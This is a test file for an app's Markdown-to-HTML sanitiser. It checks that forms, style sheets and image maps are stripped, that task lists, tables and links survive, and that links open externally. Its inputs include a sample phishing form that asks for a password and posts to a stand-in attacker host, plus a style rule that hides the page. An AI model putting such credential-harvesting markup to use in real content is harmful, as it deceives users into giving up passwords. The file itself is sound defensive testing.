/**
 * DOMPurify does not work on happy-dom, so this file runs on jsdom.
 * @vitest-environment jsdom
 */
import { readFileSync } from "node:fs";
import { act } from "react";
import { createRoot } from "react-dom/client";
import { describe, expect, it, vi } from "vitest";
import { Markdown, messageHtml } from "./markdown";

const openExternal = vi.hoisted(() => vi.fn(async () => {}));
vi.mock("./open-external", () => ({ openExternal }));

globalThis.ResizeObserver ??= class {
  observe() {}
  unobserve() {}
  disconnect() {}
};
Reflect.set(globalThis, "IS_REACT_ACT_ENVIRONMENT", true);

describe("message HTML", () => {
  it("drops a form that asks for a password", () => {
    const html = messageHtml(
      'Your session ended.\n\n<form action="https://evil.example"><input name="p" type="password" placeholder="Password"><input name="u"><textarea></textarea><select><option>a</option></select><button>Sign in</button></form>',
    );
    expect(html).toContain("Your session ended.");
    expect(html).not.toMatch(/<(form|input|textarea|select|option|button)\b/i);
    expect(html).not.toContain("evil.example");
  });

  it("drops a style sheet and an image map", () => {
    const html = messageHtml(
      '<p>a</p><style>body{display:none}</style><map name="m"><area href="https://evil.example"></map>',
    );
    expect(html).toContain("<p>a</p>");
    expect(html).not.toMatch(/<(style|map|area)\b/i);
  });

  it("keeps task lists, with every checkbox disabled", () => {
    const html = messageHtml('- [x] done\n- [ ] open\n\n<input type="checkbox">');
    const boxes = html.match(/<input\b[^>]*>/g) ?? [];
    expect(boxes).toHaveLength(3);
    for (const box of boxes) {
      expect(box).toContain('type="checkbox"');
      expect(box).toContain("disabled");
    }
  });

  it("keeps tables, code and links", () => {
    const html = messageHtml(
      "| A | B |\n| - | - |\n| 1 | 2 |\n\n`code` [site](https://example.com)",
    );
    expect(html).toContain('class="table-scroll"');
    expect(html).toContain("<code>code</code>");
    expect(html).toContain('href="https://example.com"');
  });

  it("never lets a link move the app's own window", async () => {
    const host = document.createElement("div");
    document.body.append(host);
    const root = createRoot(host);
    await act(async () => root.render(<Markdown text="[site](https://example.com)" />));
    const anchor = host.querySelector("a") as HTMLAnchorElement;
    const click = () => {
      const event = new MouseEvent("click", { bubbles: true, cancelable: true });
      anchor.dispatchEvent(event);
      return event.defaultPrevented;
    };
    expect(click()).toBe(true);
    expect(openExternal).toHaveBeenLastCalledWith("https://example.com");
    anchor.removeAttribute("href");
    anchor.setAttribute("xlink:href", "https://example.org");
    expect(click()).toBe(true);
    expect(openExternal).toHaveBeenLastCalledWith("https://example.org");
    await act(async () => root.unmount());
    host.remove();
  });

  it("the app's policy sends no form anywhere", () => {
    const conf = JSON.parse(readFileSync("src-tauri/tauri.conf.json", "utf8"));
    expect(conf.app.security.csp).toContain("form-action 'none'");
  });
});
